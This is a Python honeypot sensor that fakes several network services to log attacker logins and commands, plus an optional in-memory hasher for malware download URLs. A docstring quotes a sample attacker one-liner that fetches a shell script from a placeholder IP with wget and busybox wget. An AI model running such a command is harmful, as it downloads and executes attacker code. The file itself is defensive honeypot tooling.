#!/usr/bin/env python3
"""
sensor.py — Multi-Port Honeypot ("porttrap") + Payload Hasher
=============================================================
Runs on the internet-facing honeypot box. Two jobs in one process:

1) HONEYPOT (asyncio) — widens the attack surface beyond Cowrie's SSH by
   listening on a spread of commonly-attacked ports (telnet, ftp, redis, http,
   mysql, smtp, vnc, mongodb, elastic, docker). It speaks just enough of each
   protocol to make an attacker reveal intent — capturing credentials and full
   command sessions on telnet/ftp/redis — but NEVER executes anything.

2) PAYLOAD HASHER (background thread) — asks Splunk for download URLs seen in
   attacker commands (from EVERY sensor, SSH/Cowrie included), STREAMS each
   payload through a SHA-256 in memory (never written to disk), discards the
   bytes, and emits a `cowrie.session.file_download` event with the hash. The
   SOC backend then VirusTotal-checks that hash, so the sample shows in the
   Malware tab with a real verdict — without keeping any malware anywhere.

Both write NDJSON to LOG_PATH using the Cowrie-compatible schema, so a single
Splunk forwarder stanza ships everything. See DEPLOY_sensor.md.

SAFETY
------
- stdlib only, single file.
- Honeypot: per-connection byte cap, read timeout, global concurrency cap;
  never runs or reflects attacker input.
- Hasher: SSRF guard (public hosts only), size/time caps, no redirects, and the
  bytes only ever exist in a streaming buffer — nothing hits disk.
"""

import asyncio
import base64
import hashlib
import ipaddress
import json
import os
import secrets
import signal
import socket
import ssl
import sys
import threading
import time
import urllib.request
from datetime import datetime, timezone
from urllib.parse import urlparse, unquote_plus

# ===========================================================================
# CONFIG — honeypot
# ===========================================================================
SENSOR_NAME = os.environ.get("SENSOR_NAME", "porttrap-1")
LOG_PATH = os.environ.get("SENSOR_LOG", "/home/ubuntu/porttrap/log/porttrap.json")
BIND_ADDR = os.environ.get("SENSOR_BIND", "0.0.0.0")

# Per-connection limits
READ_TIMEOUT = 8.0          # seconds to wait for attacker bytes
MAX_BYTES = 4096            # never read more than this per connection
MAX_CONCURRENT = 512        # global cap on simultaneous handled connections
DIALOG_ROUNDS = 3          # how many prompt/response rounds for chatty protos

# Fake interactive shell (telnet/redis) — we RECORD commands, never run them.
SHELL_MAX_CMDS = 40        # stop after this many commands in one session
SHELL_IDLE = 15.0          # seconds to wait for the next command
FAKE_HOSTNAME = "svr01"

# ===========================================================================
# CONFIG — payload hasher (hash-and-discard; nothing stored)
# ===========================================================================
ENABLE_HARVESTER = os.environ.get("ENABLE_HARVESTER", "0") == "1"  # off in v2 (see ARCHITECTURE_v2.md)
HARVEST_SENSOR = "harvester"
# NOTE (v2): the harvester below still speaks Splunk's REST API from v1 and is
# OFF (ENABLE_HARVESTER=0). Re-enabling it means pointing it at ClickHouse —
# see the hardening backlog in DEPLOY.md. No credentials live in this file.
SPLUNK_URL = os.environ.get("SPLUNK_URL", "")
SPLUNK_USER = os.environ.get("SPLUNK_USER", "")
SPLUNK_PASS = os.environ.get("SPLUNK_PASS", "")
INDEX = "honeypot"
SOURCETYPE = "_json"
HARVEST_WINDOW = "-7d"              # how far back to scan for download URLs
HARVEST_INTERVAL = 300             # seconds between harvester cycles
HARVEST_MAX_BYTES = 30 * 1024 * 1024   # skip larger (a truncation hashes wrong)
HARVEST_TIMEOUT = 12               # seconds per fetch
HARVEST_MAX_PER_RUN = 25           # cap fetches per cycle
HARVEST_MAX_ATTEMPTS = 3           # retry a dead URL this many times before giving up
HARVEST_RETRY_AFTER = 6 * 3600     # seconds to wait between attempts (hosts flap)
HARVEST_STATE = os.environ.get("HARVEST_STATE", "/home/ubuntu/porttrap/harvest_seen.txt")

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

# Each port maps to a service profile. `mode` selects the interaction style.
#   banner   -> send banner, capture whatever bytes arrive, log command.input
#   telnet   -> login prompts, accept, then record the shell session
#   ftp      -> 220 banner, accept login, record FTP command session
#   redis    -> record the full command chain (CONFIG SET / SAVE / ...)
#   http     -> capture method/path/body/creds, serve a fake login page
#   connect  -> connect banner only, no auth capture
SERVICES: dict[int, dict] = {
    23:    {"service": "telnet",   "protocol": "telnet", "mode": "telnet",
            "banner": b"\r\nUbuntu 22.04.3 LTS\r\n"},
    21:    {"service": "ftp",      "protocol": "ftp",    "mode": "ftp",
            "banner": b"220 (vsFTPd 3.0.5)\r\n"},
    25:    {"service": "smtp",     "protocol": "smtp",   "mode": "banner",
            "banner": b"220 mail.local ESMTP Postfix (Ubuntu)\r\n"},
    # port 80 is owned by nginx (serves api.shucayb.com + Lets Encrypt); skip it.
    8080:  {"service": "http",     "protocol": "http",   "mode": "http",
            "banner": b""},
    3306:  {"service": "mysql",    "protocol": "mysql",  "mode": "banner",
            "banner": b"\x4a\x00\x00\x00\x0a" + b"8.0.35-0ubuntu0.22.04.1\x00"},
    5432:  {"service": "postgres", "protocol": "postgres", "mode": "connect",
            "banner": b""},
    6379:  {"service": "redis",    "protocol": "redis",  "mode": "redis",
            "banner": b""},
    5900:  {"service": "vnc",      "protocol": "vnc",    "mode": "banner",
            "banner": b"RFB 003.008\n"},
    27017: {"service": "mongodb",  "protocol": "mongodb", "mode": "connect",
            "banner": b""},
    9200:  {"service": "elastic",  "protocol": "http",   "mode": "http",
            "banner": b""},
    2375:  {"service": "docker",   "protocol": "http",   "mode": "http",
            "banner": b""},
}

# ===========================================================================
# LOGGING  (shared by the async honeypot and the harvester thread)
# ===========================================================================
_log_lock = threading.Lock()          # thread-safe: async loop + harvester thread


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _emit_line(line: str) -> None:
    """Thread-safe append of one NDJSON line, echoed to stdout for journald."""
    with _log_lock:
        try:
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(line)
        except Exception as e:            # never let logging kill a caller
            print(f"[porttrap] log write error: {e}", file=sys.stderr)
    print(line, end="", flush=True)


async def emit(event: dict) -> None:
    _emit_line(json.dumps(event, separators=(",", ":")) + "\n")


def emit_sync(event: dict) -> None:
    _emit_line(json.dumps(event, separators=(",", ":")) + "\n")


def base_event(eventid: str, peer, profile: dict, session: str, **extra) -> dict:
    ip, port = peer[0], peer[1]
    ev = {
        "eventid": eventid,
        "timestamp": _now(),
        "src_ip": ip,
        "src_port": port,
        "dst_ip": profile.get("_local_ip", "-"),
        "dst_port": profile["_port"],
        "service": profile["service"],
        "protocol": profile["protocol"],
        "sensor": SENSOR_NAME,
        "session": session,
    }
    ev.update(extra)
    return ev


# ===========================================================================
# HELPERS
# ===========================================================================
def _clean(b: bytes, limit: int = 256) -> str:
    """Decode attacker bytes to a safe, printable, length-capped string."""
    try:
        s = b.decode("utf-8", "replace")
    except Exception:
        s = repr(b)
    s = "".join(ch if 32 <= ord(ch) < 127 else "." for ch in s)
    s = s.strip()
    return s[:limit]


async def _read(reader, n=MAX_BYTES, timeout=READ_TIMEOUT) -> bytes:
    try:
        return await asyncio.wait_for(reader.read(n), timeout=timeout)
    except (asyncio.TimeoutError, ConnectionError, OSError):
        return b""


async def _write(writer, data: bytes) -> None:
    try:
        writer.write(data)
        await writer.drain()
    except (ConnectionError, OSError):
        pass


def _describe_payload(data: bytes) -> str:
    """Readable text if the probe is text; a tidy summary if it's binary/TLS.
    Keeps the live feed clean instead of showing pages of garbled bytes."""
    if not data:
        return ""
    text = _clean(data, 256)
    non_dot = sum(1 for c in text if c != ".")
    if not text or non_dot < len(text) * 0.6:
        kind = "TLS/binary" if data[:1] in (b"\x16", b"\x00", b"\x80") else "binary"
        return f"<{kind} probe · {len(data)} bytes>"
    return text


def _extract_urls(text: str) -> list[str]:
    """Pull http(s) URLs out of a command.

    Attacker one-liners chain commands, e.g.
        wget http://1.2.3.4/abc.sh||busybox wget http://1.2.3.4/abc.sh
    A plain rstrip() leaves `abc.sh||busybox` glued together (the operator is
    followed by letters), which produced junk IOCs that could never be fetched.
    So: cut the token at the FIRST shell operator, then strip punctuation.
    """
    urls = []
    raw = (text or "").replace("'", " ").replace('"', " ")
    for tok in raw.split():
        if not tok.startswith(("http://", "https://")):
            continue
        # cut at the first shell metacharacter / operator
        for op in ("||", "&&", "|", ";", "&", "`", "$(", ")", ">", "<", ","):
            idx = tok.find(op)
            if idx > 0:
                tok = tok[:idx]
        tok = tok.rstrip(";|&)>`<,'\"").rstrip()
        # sanity: must still look like a URL with a host
        if len(tok) < 12 or "/" not in tok[8:]:
            if tok.count("/") < 3 and len(tok) < 12:
                continue
        if tok and tok not in urls:
            urls.append(tok)
    return urls


# ===========================================================================
# PROTOCOL HANDLERS  (each returns after logging; never blocks long)
# ===========================================================================
def _split_lines(raw: bytes) -> list[str]:
    """Split a raw buffer into clean non-empty lines (handles pipelined input)."""
    text = raw.replace(b"\r\n", b"\n").replace(b"\r", b"\n")
    return [_clean(p, 128) for p in text.split(b"\n") if p.strip()]


def _strip_telnet(data: bytes) -> bytes:
    """Drop telnet IAC negotiation triplets (0xFF cmd option) so we log clean text."""
    out = bytearray()
    i = 0
    while i < len(data):
        if data[i] == 0xFF:      # IAC — skip this byte + the 2 that follow
            i += 3
            continue
        out.append(data[i])
        i += 1
    return bytes(out)


# Canned, inert responses so an attacker keeps typing and reveals their playbook.
# NOTHING here runs anything — it's all static text.
def _shell_response(cmd: str):
    """Return fake output bytes for a command, or None to end the session."""
    low = cmd.strip().lower()
    first = low.split(" ")[0] if low else ""
    if first in ("exit", "quit", "logout"):
        return None
    if low.startswith("uname"):
        return b"Linux svr01 5.4.0-84-generic #94-Ubuntu SMP x86_64 GNU/Linux\n"
    if first == "whoami":
        return b"root\n"
    if first == "id":
        return b"uid=0(root) gid=0(root) groups=0(root)\n"
    if first == "pwd":
        return b"/root\n"
    if first == "hostname":
        return FAKE_HOSTNAME.encode() + b"\n"
    if low.startswith("cat /proc/cpuinfo"):
        return (b"processor\t: 0\nmodel name\t: Intel(R) Xeon(R) CPU @ 2.30GHz\n"
                b"processor\t: 1\nmodel name\t: Intel(R) Xeon(R) CPU @ 2.30GHz\n")
    if low.startswith("cat /proc/meminfo") or first == "free":
        return b"MemTotal:        2039556 kB\nMemFree:         1466210 kB\n"
    if low.startswith("cat /etc/passwd"):
        return (b"root:x:0:0:root:/root:/bin/bash\n"
                b"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
    if first == "busybox":
        return b"BusyBox v1.30.1 (2020-06-01) multi-call binary.\n"
    if first in ("ls", "dir", "ps", "netstat", "ifconfig", "ip"):
        return b"\n"
    if first in ("wget", "curl", "tftp"):
        # the full command (incl. the payload URL) is logged as command.input;
        # the harvester hashes the URL later. We NEVER fetch here.
        return b"\n"
    return b""   # unknown command -> blank line, keep them going


async def _telnet_shell(reader, writer, peer, profile, session, pending=None):
    """A fake shell that records every command. Returns nothing to execute."""
    prompt = f"root@{FAKE_HOSTNAME}:~# ".encode()
    await _write(writer, b"\r\nWelcome to Ubuntu 22.04.3 LTS\r\n" + prompt)

    count = 0
    queue = list(pending or [])
    while count < SHELL_MAX_CMDS:
        if not queue:
            raw = await _read(reader, 1024, timeout=SHELL_IDLE)
            if not raw:
                break
            queue = _split_lines(_strip_telnet(raw))
            if not queue:
                continue
        cmd = queue.pop(0)
        count += 1
        await emit(base_event("cowrie.command.input", peer, profile, session,
                              input=cmd, message="telnet shell command"))
        resp = _shell_response(cmd)
        if resp is None:                       # exit/quit
            await _write(writer, b"logout\r\n")
            return
        await _write(writer, resp + prompt)


async def handle_telnet(reader, writer, peer, profile, session):
    await _write(writer, profile["banner"] + b"login: ")
    lines = _split_lines(_strip_telnet(await _read(reader, 512)))
    user = lines[0] if lines else ""
    # if the client pipelined creds, the 2nd line is the password; else prompt
    if len(lines) >= 2:
        pw = lines[1]
        pending = lines[2:]          # anything after = commands they pipelined
    else:
        await _write(writer, b"Password: ")
        pw_lines = _split_lines(_strip_telnet(await _read(reader, 256)))
        pw = pw_lines[0] if pw_lines else ""
        pending = pw_lines[1:]
    # Accept the login and drop them into a fake shell so we can watch what they
    # do next — exactly the Cowrie idea, extended to telnet.
    await emit(base_event("cowrie.login.success", peer, profile, session,
                          username=user or "-", password=pw or "-",
                          message=f"telnet login accepted {user}/{pw}"))
    await _telnet_shell(reader, writer, peer, profile, session, pending=pending)


def _ftp_reply(verb: str, arg: str) -> bytes:
    """Plausible FTP response code for a post-login command."""
    replies = {
        "SYST": b"215 UNIX Type: L8\r\n",
        "PWD":  b'257 "/" is the current directory\r\n',
        "TYPE": b"200 Switching to Binary mode.\r\n",
        "CWD":  b"250 Directory successfully changed.\r\n",
        "CDUP": b"250 Directory successfully changed.\r\n",
        "PASV": b"227 Entering Passive Mode (127,0,0,1,10,20)\r\n",
        "FEAT": b"211 Features:\r\n UTF8\r\n211 End\r\n",
        "NOOP": b"200 NOOP ok.\r\n",
        # data-channel commands: we never open one, so they "fail" — but we've
        # already logged the intent (the file name they wanted).
        "LIST": b"425 Use PORT or PASV first.\r\n",
        "NLST": b"425 Use PORT or PASV first.\r\n",
        "RETR": b"550 Failed to open file.\r\n",
        "STOR": b"553 Could not create file.\r\n",
    }
    return replies.get(verb, b"200 OK.\r\n")


async def handle_ftp(reader, writer, peer, profile, session):
    """Accept the login, then record the FTP command session (CWD/LIST/STOR/…)."""
    await _write(writer, profile["banner"])
    user = pw = ""
    authed = False
    count = 0
    buf = b""
    while count < SHELL_MAX_CMDS:
        chunk = await _read(reader, 512, timeout=SHELL_IDLE)
        if not chunk and not buf:
            break
        buf += chunk
        made_progress = False
        while b"\n" in buf:
            made_progress = True
            raw_line, buf = buf.split(b"\n", 1)
            line = _clean(raw_line.replace(b"\r", b""), 200)
            if not line:
                continue
            count += 1
            verb = line.split(" ")[0].upper()
            arg = line[len(verb):].strip()
            if verb == "USER":
                user = arg
                await _write(writer, b"331 Please specify the password.\r\n")
            elif verb == "PASS":
                pw = arg
                authed = True
                # accept the login so we can watch the session that follows
                await emit(base_event("cowrie.login.success", peer, profile, session,
                                      username=user or "-", password=pw or "-",
                                      message=f"ftp login accepted {user}/{pw}"))
                await _write(writer, b"230 Login successful.\r\n")
            elif verb == "QUIT":
                await _write(writer, b"221 Goodbye.\r\n")
                return
            else:
                # every real command after login is intel — log it
                if authed:
                    await emit(base_event("cowrie.command.input", peer, profile, session,
                                          input=line, message="ftp command"))
                await _write(writer, _ftp_reply(verb, arg))
        if not chunk and not made_progress:
            break


def _redis_reply(cmd0: str) -> bytes:
    if cmd0 == "PING":
        return b"+PONG\r\n"
    if cmd0 == "INFO":
        return b"$31\r\nredis_version:6.2.6\nrole:master\n\r\n"
    if cmd0 in ("GET", "TYPE"):
        return b"$-1\r\n"
    return b"+OK\r\n"     # CONFIG/SET/SAVE/SELECT/SLAVEOF/FLUSHALL/etc.


async def handle_redis(reader, writer, peer, profile, session):
    """Full command session. Attackers chain CONFIG SET / SET / SAVE to plant
    payloads — we accept and record the whole sequence (but never run it)."""
    for _ in range(SHELL_MAX_CMDS):
        data = await _read(reader, MAX_BYTES, timeout=SHELL_IDLE)
        if not data:
            break
        text = data.decode("utf-8", "replace")
        # strip only true RESP framing markers ("*2", "$4") — keep bare "*" so
        # cron payloads like "* * * * *" survive intact
        def _framing(t):
            return len(t) >= 2 and t[0] in "*$" and t[1:].lstrip("-").isdigit()
        tokens = [t for t in text.replace("\r", " ").replace("\n", " ").split(" ")
                  if t and not _framing(t)]
        if not tokens:
            await _write(writer, b"+OK\r\n")
            continue
        cmd0 = tokens[0].upper()
        cmdline = _clean(" ".join(tokens).encode(), 256)
        if cmd0 == "AUTH":
            pw = tokens[-1] if len(tokens) > 1 else "-"
            await emit(base_event("cowrie.login.success", peer, profile, session,
                                  username="default", password=_clean(pw.encode(), 64),
                                  message="redis AUTH accepted"))
            await _write(writer, b"+OK\r\n")
            continue
        await emit(base_event("cowrie.command.input", peer, profile, session,
                              input=cmdline, message="redis command"))
        await _write(writer, _redis_reply(cmd0))


FAKE_LOGIN_PAGE = ("""<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>Sign in</title><meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{box-sizing:border-box}
body{margin:0;font-family:-apple-system,'Segoe UI',Roboto,Arial,sans-serif;
background:#0f172a;background-image:radial-gradient(1000px 500px at 50% -10%,#1e293b,#0f172a);
display:flex;min-height:100vh;align-items:center;justify-content:center}
.card{background:#fff;width:350px;padding:38px 34px;border-radius:14px;
box-shadow:0 24px 70px rgba(0,0,0,.45)}
.logo{width:48px;height:48px;border-radius:12px;background:linear-gradient(135deg,#4f46e5,#3730a3);
margin:0 auto 18px;display:flex;align-items:center;justify-content:center;color:#fff;font-size:22px}
h1{font-size:18px;text-align:center;margin:0 0 4px;color:#111827}
.sub{text-align:center;color:#6b7280;font-size:13px;margin:0 0 26px}
label{display:block;font-size:12px;color:#374151;margin:14px 0 6px;font-weight:600}
input{width:100%;padding:11px 13px;border:1px solid #d1d5db;border-radius:9px;font-size:14px}
input:focus{outline:none;border-color:#4f46e5;box-shadow:0 0 0 3px rgba(79,70,229,.15)}
button{width:100%;margin-top:22px;padding:12px;background:#4f46e5;color:#fff;border:0;
border-radius:9px;font-size:14px;font-weight:600;cursor:pointer}
button:hover{background:#4338ca}
.foot{text-align:center;color:#9ca3af;font-size:11px;margin-top:20px}
</style></head><body>
<form class="card" method="POST" action="/login">
<div class="logo">&#9670;</div>
<h1>Administrator Sign in</h1>
<div class="sub">System Management Console</div>
<label>Username</label><input name="username" autocomplete="off">
<label>Password</label><input name="password" type="password">
<button type="submit">Sign in</button>
<div class="foot">&copy; 2024 System Console &middot; v2.4.1</div>
</form></body></html>""").encode("utf-8")


def _creds_from_body(body: str):
    """Pull username/password out of a POSTed form or JSON-ish body."""
    fields = {}
    for pair in body.replace("&", " ").replace(",", " ").split():
        if "=" in pair:
            k, _, v = pair.partition("=")
            fields[k.strip().strip('"{}').lower()] = unquote_plus(v.strip().strip('"{}'))
        elif ":" in pair:
            k, _, v = pair.partition(":")
            fields[k.strip().strip('"{}').lower()] = v.strip().strip('"{}')
    user = fields.get("username") or fields.get("user") or fields.get("login") or ""
    pw = fields.get("password") or fields.get("pass") or fields.get("passwd") or ""
    return user, pw


async def handle_http(reader, writer, peer, profile, session):
    data = await _read(reader, MAX_BYTES)
    if not data:
        return
    head_raw, _, body_raw = data.partition(b"\r\n\r\n")
    lines = head_raw.split(b"\r\n")
    request_line = _clean(lines[0] if lines else b"", 256)
    parts = request_line.split(" ")
    method = parts[0] if parts else "-"
    path = parts[1] if len(parts) > 1 else "-"

    # Not a real HTTP request (TLS handshake / binary scan)? Log a tidy summary
    # instead of garbled bytes and drop it.
    _HTTP_VERBS = {"GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH", "TRACE", "CONNECT"}
    if method.upper() not in _HTTP_VERBS and "HTTP/" not in request_line.upper():
        await emit(base_event("cowrie.command.input", peer, profile, session,
                              input=_describe_payload(data), message="non-http probe"))
        return

    ua = host = ""
    auth_user = auth_pw = ""
    for h in lines[1:]:
        low = h.lower()
        if low.startswith(b"user-agent:"):
            ua = _clean(h.split(b":", 1)[1], 200)
        elif low.startswith(b"host:"):
            host = _clean(h.split(b":", 1)[1], 100)
        elif low.startswith(b"authorization: basic "):
            try:
                raw = base64.b64decode(h.split(b" ", 2)[2]).decode("utf-8", "replace")
                auth_user, _, auth_pw = raw.partition(":")
            except Exception:
                pass

    body = _clean(body_raw, 400)

    # 1) always log the request itself (method + path + body = the exploit attempt)
    await emit(base_event("cowrie.command.input", peer, profile, session,
                          input=request_line, http_method=method, url=path,
                          host=host, user_agent=ua,
                          body=body if body else "-", message="http request"))

    # 2) credentials from basic-auth OR a POSTed login form
    body_user, body_pw = _creds_from_body(body) if body else ("", "")
    login_user = auth_user or body_user
    login_pw = auth_pw or body_pw
    if login_user or login_pw:
        await emit(base_event("cowrie.login.failed", peer, profile, session,
                              username=_clean((login_user or "-").encode(), 64),
                              password=_clean((login_pw or "-").encode(), 64),
                              message="http login attempt"))

    # 3) respond with a fake admin login page to draw out a credential POST
    page = FAKE_LOGIN_PAGE
    await _write(writer,
                 b"HTTP/1.1 200 OK\r\nServer: nginx/1.18.0 (Ubuntu)\r\n"
                 b"Content-Type: text/html\r\nContent-Length: "
                 + str(len(page)).encode() + b"\r\nConnection: close\r\n\r\n" + page)


async def handle_banner(reader, writer, peer, profile, session):
    """Send banner, capture whatever the client sends, log as command.input."""
    if profile["banner"]:
        await _write(writer, profile["banner"])
    data = await _read(reader, MAX_BYTES)
    payload = _describe_payload(data)
    if payload:
        await emit(base_event("cowrie.command.input", peer, profile, session,
                              input=payload, message=f"{profile['service']} probe"))


async def handle_connect(reader, writer, peer, profile, session):
    """Connect-only telemetry (no useful cleartext dialog). Drain briefly."""
    await _read(reader, 512, timeout=2.0)


HANDLERS = {
    "telnet": handle_telnet,
    "ftp": handle_ftp,
    "redis": handle_redis,
    "http": handle_http,
    "banner": handle_banner,
    "connect": handle_connect,
}

# ===========================================================================
# PAYLOAD HASHER  (background thread — hash-and-discard, nothing stored)
# ===========================================================================
def _url_is_public(host: str) -> bool:
    """SSRF guard: refuse any host that resolves to a private/internal address."""
    try:
        infos = socket.getaddrinfo(host, None)
    except Exception:
        return False
    for info in infos:
        try:
            ip = ipaddress.ip_address(info[4][0])
        except Exception:
            return False
        if (ip.is_private or ip.is_loopback or ip.is_link_local
                or ip.is_reserved or ip.is_multicast or ip.is_unspecified):
            return False
    return True


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Refuse redirects so a payload URL can't bounce us to an internal host."""
    def redirect_request(self, *a, **k):
        return None


def splunk_search(spl: str) -> list[dict]:
    """Minimal Splunk oneshot REST search. Returns [] on any error."""
    body = urllib.parse.urlencode({
        "search": spl, "output_mode": "json", "exec_mode": "oneshot",
        "earliest_time": HARVEST_WINDOW, "latest_time": "now", "count": 500,
    }).encode()
    auth = base64.b64encode(f"{SPLUNK_USER}:{SPLUNK_PASS}".encode()).decode()
    req = urllib.request.Request(
        f"{SPLUNK_URL}/services/search/jobs", data=body,
        headers={"Authorization": f"Basic {auth}"})
    try:
        with urllib.request.urlopen(req, timeout=45, context=_SSL) as r:
            payload = json.loads(r.read().decode("utf-8", "replace"))
        return payload.get("results", []) or []
    except Exception as e:
        print(f"[harvester] splunk search error: {e}", file=sys.stderr)
        return []


def hash_payload(url: str):
    """Stream the payload through SHA-256 in memory. Returns (shasum, size) or
    None. Bytes are NEVER written to disk and are discarded as we go."""
    try:
        p = urlparse(url)
        if p.scheme not in ("http", "https") or not p.hostname:
            return None
        if not _url_is_public(p.hostname):
            print(f"[harvester] blocked non-public URL: {url}", file=sys.stderr)
            return None
        opener = urllib.request.build_opener(
            _NoRedirect, urllib.request.HTTPSHandler(context=_SSL))
        req = urllib.request.Request(
            url, headers={"User-Agent": "Wget/1.20.3 (linux-gnu)"})
        h = hashlib.sha256()
        total = 0
        with opener.open(req, timeout=HARVEST_TIMEOUT) as r:
            while True:
                chunk = r.read(65536)
                if not chunk:
                    break
                total += len(chunk)
                if total > HARVEST_MAX_BYTES:
                    print(f"[harvester] too big (>{HARVEST_MAX_BYTES}B), skip {url}",
                          file=sys.stderr)
                    return None
                h.update(chunk)
                del chunk                 # drop the bytes as we go
        if total == 0:
            return None
        return h.hexdigest(), total
    except Exception as e:
        print(f"[harvester] fetch error for {url}: {e}", file=sys.stderr)
        return None


def _harvest_load_seen() -> dict:
    """State: {url: [attempts, last_ts, done]}.

    Malware hosts flap — a URL that's dead now is often live an hour later, so
    one attempt per URL forever (the old behaviour) permanently lost payloads.
    Successful hashes are recorded as done=1 and never re-fetched.
    Legacy state lines (bare URLs, no metadata) are read as done=1.
    """
    state = {}
    try:
        with open(HARVEST_STATE, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                parts = line.split("\t")
                if len(parts) == 4:
                    url, attempts, last_ts, done = parts
                    try:
                        state[url] = [int(attempts), float(last_ts), int(done)]
                    except ValueError:
                        state[url] = [HARVEST_MAX_ATTEMPTS, 0.0, 1]
                else:
                    state[parts[0]] = [HARVEST_MAX_ATTEMPTS, 0.0, 1]   # legacy
    except FileNotFoundError:
        pass
    return state


def _harvest_save_state(state: dict):
    try:
        os.makedirs(os.path.dirname(HARVEST_STATE) or ".", exist_ok=True)
        tmp = HARVEST_STATE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for url, (attempts, last_ts, done) in state.items():
                f.write(f"{url}\t{attempts}\t{last_ts}\t{done}\n")
        os.replace(tmp, HARVEST_STATE)
    except Exception as e:
        print(f"[harvester] state write error: {e}", file=sys.stderr)


def _harvest_should_try(state: dict, url: str) -> bool:
    """Retry a failed URL up to HARVEST_MAX_ATTEMPTS, spaced HARVEST_RETRY_AFTER."""
    rec = state.get(url)
    if rec is None:
        return True
    attempts, last_ts, done = rec
    if done:
        return False
    if attempts >= HARVEST_MAX_ATTEMPTS:
        return False
    return (time.time() - last_ts) >= HARVEST_RETRY_AFTER


def harvest_run_once() -> int:
    spl = (
        f'search index={INDEX} sourcetype="{SOURCETYPE}" '
        'eventid=cowrie.command.input (input="*http://*" OR input="*https://*") '
        '| stats latest(src_ip) as src_ip by input | head 300'
    )
    rows = splunk_search(spl)
    state = _harvest_load_seen()
    done = 0
    dirty = False
    for r in rows:
        if done >= HARVEST_MAX_PER_RUN:
            break
        src_ip = r.get("src_ip", "-")
        for url in _extract_urls(r.get("input", "")):
            if done >= HARVEST_MAX_PER_RUN:
                break
            if not _harvest_should_try(state, url):
                continue
            attempts = state.get(url, [0, 0.0, 0])[0] + 1
            state[url] = [attempts, time.time(), 0]   # provisional: failed
            dirty = True
            res = hash_payload(url)
            done += 1
            if not res:
                continue
            state[url] = [attempts, time.time(), 1]   # success — never retry
            shasum, size = res
            emit_sync({
                "eventid": "cowrie.session.file_download",
                "timestamp": _now(),
                "src_ip": src_ip or "-",
                "url": url,
                "outfile": "-",             # never stored
                "shasum": shasum,
                "size": size,
                "sensor": HARVEST_SENSOR,
                "session": shasum[:12],
                "note": "hashed in memory; file not stored",
            })
            print(f"[harvester] hashed {size}B {shasum[:12]}… from {url}",
                  file=sys.stderr)
    if dirty:
        _harvest_save_state(state)
    return done


def harvester_loop(stop: threading.Event):
    print(f"[harvester] enabled — splunk={SPLUNK_URL} every {HARVEST_INTERVAL}s",
          file=sys.stderr)
    while not stop.is_set():
        try:
            n = harvest_run_once()
            print(f"[harvester] cycle done, {n} URLs processed", file=sys.stderr)
        except Exception as e:
            print(f"[harvester] cycle error: {e}", file=sys.stderr)
        stop.wait(HARVEST_INTERVAL)      # interruptible sleep


# ===========================================================================
# CONNECTION DISPATCH
# ===========================================================================
_sem = asyncio.Semaphore(MAX_CONCURRENT)


def make_handler(profile: dict):
    async def _handle(reader, writer):
        peer = writer.get_extra_info("peername") or ("-", 0)
        local = writer.get_extra_info("sockname") or ("-", 0)
        profile["_local_ip"] = local[0]
        session = secrets.token_hex(6)

        # log every touch, even a bare port scan
        await emit(base_event("cowrie.session.connect", peer, profile, session,
                              message=f"connection to {profile['service']} "
                                      f"on {profile['_port']}"))

        if _sem.locked():
            # over capacity: we still logged the connect, just close politely
            writer.close()
            return

        async with _sem:
            try:
                handler = HANDLERS[profile["mode"]]
                await handler(reader, writer, peer, profile, session)
            except Exception as e:
                print(f"[porttrap] handler error {profile['service']}: {e}",
                      file=sys.stderr)
            finally:
                try:
                    writer.close()
                    await asyncio.wait_for(writer.wait_closed(), timeout=2.0)
                except Exception:
                    pass
    return _handle


async def main():
    os.makedirs(os.path.dirname(LOG_PATH) or ".", exist_ok=True)

    servers = []
    started, failed = [], []
    for port, profile in SERVICES.items():
        profile = dict(profile)
        profile["_port"] = port
        try:
            srv = await asyncio.start_server(
                make_handler(profile), BIND_ADDR, port,
                reuse_address=True, backlog=128,
            )
            servers.append(srv)
            started.append(port)
        except OSError as e:
            failed.append((port, str(e)))

    print(f"[porttrap] sensor='{SENSOR_NAME}' log={LOG_PATH}", file=sys.stderr)
    print(f"[porttrap] listening on {len(started)} ports: "
          f"{sorted(started)}", file=sys.stderr)
    if failed:
        for p, e in failed:
            print(f"[porttrap] could NOT bind {p}: {e} "
                  f"(privileged port? use iptables redirect or CAP_NET_BIND_SERVICE)",
                  file=sys.stderr)

    if not servers:
        print("[porttrap] no ports bound — exiting", file=sys.stderr)
        return

    # start the payload hasher in a background thread (blocking I/O, off the loop)
    harvest_stop = threading.Event()
    if ENABLE_HARVESTER:
        threading.Thread(target=harvester_loop, args=(harvest_stop,),
                         daemon=True).start()

    stop = asyncio.Event()

    def _shutdown(*_):
        stop.set()

    loop = asyncio.get_running_loop()
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            loop.add_signal_handler(sig, _shutdown)
        except NotImplementedError:
            pass

    async with servers[0]:  # keep loop alive
        await stop.wait()

    print("[porttrap] shutting down", file=sys.stderr)
    harvest_stop.set()
    for srv in servers:
        srv.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
